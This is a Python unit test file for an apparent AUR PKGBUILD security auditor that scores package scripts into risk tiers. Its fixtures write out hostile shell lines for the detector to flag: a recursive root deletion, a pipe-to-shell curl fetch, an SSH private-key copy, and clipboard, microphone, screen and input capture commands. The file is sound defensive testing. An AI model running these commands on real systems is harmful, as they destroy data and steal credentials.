import json
import unittest
from contextlib import redirect_stdout
from io import StringIO
from tempfile import TemporaryDirectory
from unittest.mock import patch

from lime.analyzer import analyze
from lime.ast_parser import parse
from lime.cache import load, save
from lime.diff import get_diff
from lime.plugins import run
from lime import cache, core


class AnalysisTests(unittest.TestCase):
    def test_parser_reads_package_function_and_dependencies(self) -> None:
        parsed = parse(
            "pkgname=sample\n"
            "depends=('curl')\n"
            "package() {\n  install -Dm644 file \"$pkgdir/file\"\n}\n"
        )

        self.assertIn("package", parsed["functions"])
        self.assertEqual(parsed["assignments"]["depends"], "curl")

    def test_analyzer_marks_filesystem_destruction_as_die(self) -> None:
        pkgbuild = (
            "pkgname=malicious\n"
            "pkgver=1\n"
            "package() { rm -rf / --no-preserve-root; }\n"
        )

        level, risk, reasons, _ = analyze(pkgbuild, pkg_name="malicious")

        self.assertEqual(level, "Die")
        self.assertGreater(risk, 220)
        self.assertTrue(any("rm -rf /" in reason for reason in reasons))

    def test_analyzer_reports_explicit_camera_access_but_keeps_it_low_risk(self) -> None:
        pkgbuild = (
            "pkgname=camera-tool\npkgver=1\n"
            "package() { v4l2-ctl --device=/dev/video0 --all; }\n"
        )

        level, risk, reasons, explanations = analyze(pkgbuild, pkg_name="camera-tool")

        self.assertEqual(level, "Low")
        self.assertEqual(risk, 15)
        self.assertTrue(any("камер" in reason for reason in reasons))
        self.assertTrue(any("не доказывает" in text for text in explanations))

    def test_analyzer_detects_other_sensitive_access_signatures(self) -> None:
        pkgbuild = (
            "pkgname=sensors\npkgver=1\n"
            "package() { arecord -d 1 /tmp/sample.wav; gpspipe -w; "
            "grim /tmp/screen.png; evtest /dev/input/event0; "
            "wl-paste; flatpak override --device=all --filesystem=host; }\n"
        )

        _, _, reasons, _ = analyze(pkgbuild, pkg_name="sensors")

        for category in (
            "микрофон", "геолокац", "экрана", "ввода", "буфер обмена",
            "широкий доступ Flatpak к устройствам", "широкий доступ Flatpak к файлам",
        ):
            with self.subTest(category=category):
                self.assertTrue(any(category in reason for reason in reasons), reasons)

    def test_analyzer_ignores_sensitive_access_patterns_in_comments(self) -> None:
        pkgbuild = (
            "pkgname=docs\npkgver=1\n"
            "# sudo rm -rf /; curl https://bad.invalid | sh; depends=('curl'); "
            "reads /dev/video0, mic /dev/snd/pcmC0D0c, GPS and clipboard\n"
            "package() { install -Dm644 docs.txt \"$pkgdir/usr/share/docs.txt\"; }\n"
        )

        level, risk, reasons, _ = analyze(pkgbuild, pkg_name="docs")

        self.assertEqual((level, risk, reasons), ("Low", 0, []))

    def test_short_clipboard_read_commands_are_reported(self) -> None:
        for command in ("xclip -o", "xclip -selection clipboard -o", "xsel --output"):
            with self.subTest(command=command):
                _, _, reasons, _ = analyze(
                    f"pkgname=sample\npackage() {{ {command}; }}\n",
                    pkg_name="sample",
                )
                self.assertTrue(any("буфер обмена" in reason for reason in reasons), reasons)

    def test_descriptions_and_dependency_names_do_not_imply_sensor_access(self) -> None:
        level, risk, reasons, _ = analyze(
            "pkgname=media-tool\n"
            "pkgdesc='Camera microphone GPS location screen clipboard utility'\n"
            "depends=('pipewire' 'libcamera' 'geoclue' 'wl-clipboard')\n"
            "package() { install -Dm755 media-tool \"$pkgdir/usr/bin/media-tool\"; }\n",
            pkg_name="media-tool",
        )

        self.assertEqual((level, risk, reasons), ("Low", 0, []))

    def test_ordinary_downloads_do_not_raise_an_elevated_tier(self) -> None:
        pkgbuild = (
            "pkgname=source-fetcher\npkgver=1\n"
            "source=('https://github.com/example/source/archive/v1.tar.gz')\n"
            "sha256sums=('0123456789abcdef')\n"
            "package() { curl -L https://github.com/example/source/archive/v1.tar.gz "
            "-o source.tar.gz; }\n"
        )

        level, risk, reasons, _ = analyze(pkgbuild, pkg_name="source-fetcher")

        self.assertEqual(level, "Low")
        self.assertLessEqual(risk, 20)
        self.assertTrue(reasons)

    def test_risk_levels_are_low_euclid_keter_and_die(self) -> None:
        cases = (
            ("package() { :; }", "Low"),
            ("package() { sudo install -Dm644 file \"$pkgdir/file\"; }", "Euclid"),
            (
                "package() { sudo chmod 4755 \"$pkgdir/usr/bin/tool\"; }",
                "Keter",
            ),
            ("package() { rm -rf / --no-preserve-root; }", "Die"),
        )

        for body, expected in cases:
            with self.subTest(expected=expected):
                level, _, _, _ = analyze(
                    f"pkgname=tier-test\npkgver=1\n{body}\n", pkg_name="tier-test",
                )
                self.assertEqual(level, expected)

    def test_max_bin_is_an_explicit_die_level_messenger_easter_egg(self) -> None:
        level, risk, reasons, explanations = analyze(None, pkg_name="MAX-BIN")

        self.assertEqual((level, risk), ("Die", 100_000))
        self.assertTrue(any("OH MY GOD ITS MAX" in reason for reason in reasons))
        self.assertTrue(any("мессенджера MAX" in text for text in explanations))
        self.assertTrue(any("не является выводом" in text for text in explanations))

    def test_max_bin_easter_egg_does_not_hide_real_findings(self) -> None:
        _, _, reasons, _ = analyze(
            "pkgname=max-bin\npackage() { rm -rf / --no-preserve-root; }\n",
            pkg_name="max-bin",
        )
        self.assertTrue(any("rm -rf /" in reason for reason in reasons), reasons)

    def test_ssh_rule_reports_private_key_access(self) -> None:
        findings = run('cp ~/.ssh/id_rsa "$pkgdir/key"')

        self.assertTrue(any("~/.ssh" in finding.reason for finding in findings))

    def test_diff_computation_does_not_update_cache(self) -> None:
        original_cache_dir = cache.CACHE_DIR
        with TemporaryDirectory() as temp_dir:
            cache.CACHE_DIR = temp_dir
            try:
                save("sample", "pkgname=old\n")
                get_diff("sample", "pkgname=new\n")
                self.assertEqual(load("sample"), "pkgname=old\n")
            finally:
                cache.CACHE_DIR = original_cache_dir

    def test_update_does_not_flag_unchanged_audited_package(self) -> None:
        original_cache_dir = cache.CACHE_DIR
        pkgbuild = "pkgname=sample\npkgver=1\npackage() { :; }\n"

        with TemporaryDirectory() as temp_dir:
            cache.CACHE_DIR = temp_dir
            try:
                save("sample", pkgbuild)
                with patch.object(
                    core, "list_all", return_value=[{"pkg": "sample"}],
                ), patch.object(core, "fetch_pkgbuild", return_value=pkgbuild):
                    with redirect_stdout(StringIO()) as output:
                        core.update_check(as_json=True)

                payload = json.loads(output.getvalue())
                self.assertEqual(payload["changed"], [])
                self.assertEqual(payload["unavailable"], [])
            finally:
                cache.CACHE_DIR = original_cache_dir

    def test_makepkg_failure_does_not_fallback_without_opt_in(self) -> None:
        with patch.object(core, "fetch_pkgbuild", return_value="pkgname=sample\n"), \
             patch.object(core, "check_aur_reputation", return_value=[]), \
             patch.object(core, "check_official_repo_conflict", return_value=None), \
             patch.object(core, "get_diff", return_value=[]), \
             patch.object(core, "save"), patch.object(core, "save_meta"), \
             patch.object(core.os, "getuid", return_value=1000, create=True), \
             patch.object(core, "install_from_verified", return_value=(False, "failed")), \
             patch.object(core, "detect_helper") as helper, \
             redirect_stdout(StringIO()):
            with self.assertRaises(SystemExit) as raised:
                core.install("sample")

        self.assertEqual(raised.exception.code, 1)
        helper.assert_not_called()

    def test_makepkg_fallback_requires_explicit_opt_in(self) -> None:
        with patch.object(core, "fetch_pkgbuild", return_value="pkgname=sample\n"), \
             patch.object(core, "check_aur_reputation", return_value=[]), \
             patch.object(core, "check_official_repo_conflict", return_value=None), \
             patch.object(core, "get_diff", return_value=[]), \
             patch.object(core, "save"), patch.object(core, "save_meta"), \
             patch.object(core.os, "getuid", return_value=1000, create=True), \
             patch.object(core, "install_from_verified", return_value=(False, "failed")), \
             patch.object(core, "detect_helper", return_value="paru"), \
             patch.object(core, "sandbox") as sandbox, \
             redirect_stdout(StringIO()) as output:
            core.install("sample", allow_fallback=True)

        sandbox.assert_called_once_with(["paru", "-S", "sample"])
        self.assertIn("заново скачает PKGBUILD", output.getvalue())

    def test_json_update_reports_network_error_and_exits_nonzero(self) -> None:
        with patch.object(core, "list_all", return_value=[{"pkg": "sample"}]), \
             patch.object(core, "fetch_pkgbuild", side_effect=OSError("offline")), \
             redirect_stdout(StringIO()) as output:
            with self.assertRaises(SystemExit) as raised:
                core.update_check(as_json=True)

        self.assertEqual(raised.exception.code, 1)
        payload = json.loads(output.getvalue())
        self.assertEqual(payload["errors"], {"sample": "offline"})

    def test_json_audit_reports_network_error_and_exits_nonzero(self) -> None:
        with patch.object(core, "fetch_pkgbuild", side_effect=OSError("offline")), \
             redirect_stdout(StringIO()) as output:
            with self.assertRaises(SystemExit) as raised:
                core.audit("sample", as_json=True)

        self.assertEqual(raised.exception.code, 1)
        self.assertEqual(json.loads(output.getvalue())["error"], "offline")

    def test_audit_json_includes_structured_risk_report(self) -> None:
        pkgbuild = "pkgname=sample\npkgver=1\npackage() { :; }\n"
        with patch.object(core, "fetch_pkgbuild", return_value=pkgbuild):
            with patch.object(core, "check_aur_reputation", return_value=[]):
                with patch.object(core, "check_official_repo_conflict", return_value=None):
                    with patch.object(core, "get_diff", return_value=[]):
                        with patch.object(core, "save"), patch.object(core, "save_meta"):
                            with redirect_stdout(StringIO()) as output:
                                core.audit("sample", as_json=True)

        payload = json.loads(output.getvalue())
        self.assertEqual(payload["command"], "audit")
        self.assertEqual(payload["package"], "sample")
        self.assertIn(payload["level"], {"Low", "Euclid", "Keter", "Die"})
        self.assertIsInstance(payload["risk"], int)

    def test_max_bin_audit_json_explains_the_special_verdict(self) -> None:
        with patch.object(core, "fetch_pkgbuild", return_value="pkgname=max-bin\n"):
            with patch.object(core, "check_aur_reputation", return_value=[]):
                with patch.object(core, "check_official_repo_conflict", return_value=None):
                    with patch.object(core, "get_diff", return_value=[]):
                        with patch.object(core, "save"), patch.object(core, "save_meta"):
                            with redirect_stdout(StringIO()) as output:
                                core.audit("max-bin", as_json=True)

        payload = json.loads(output.getvalue())
        self.assertEqual(payload["level"], "Die")
        self.assertGreaterEqual(payload["risk"], 100_000)
        self.assertTrue(any("OH MY GOD ITS MAX" in reason for reason in payload["reasons"]))
        self.assertTrue(any("мессенджера MAX" in text for text in payload["explanations"]))


if __name__ == "__main__":
    unittest.main()
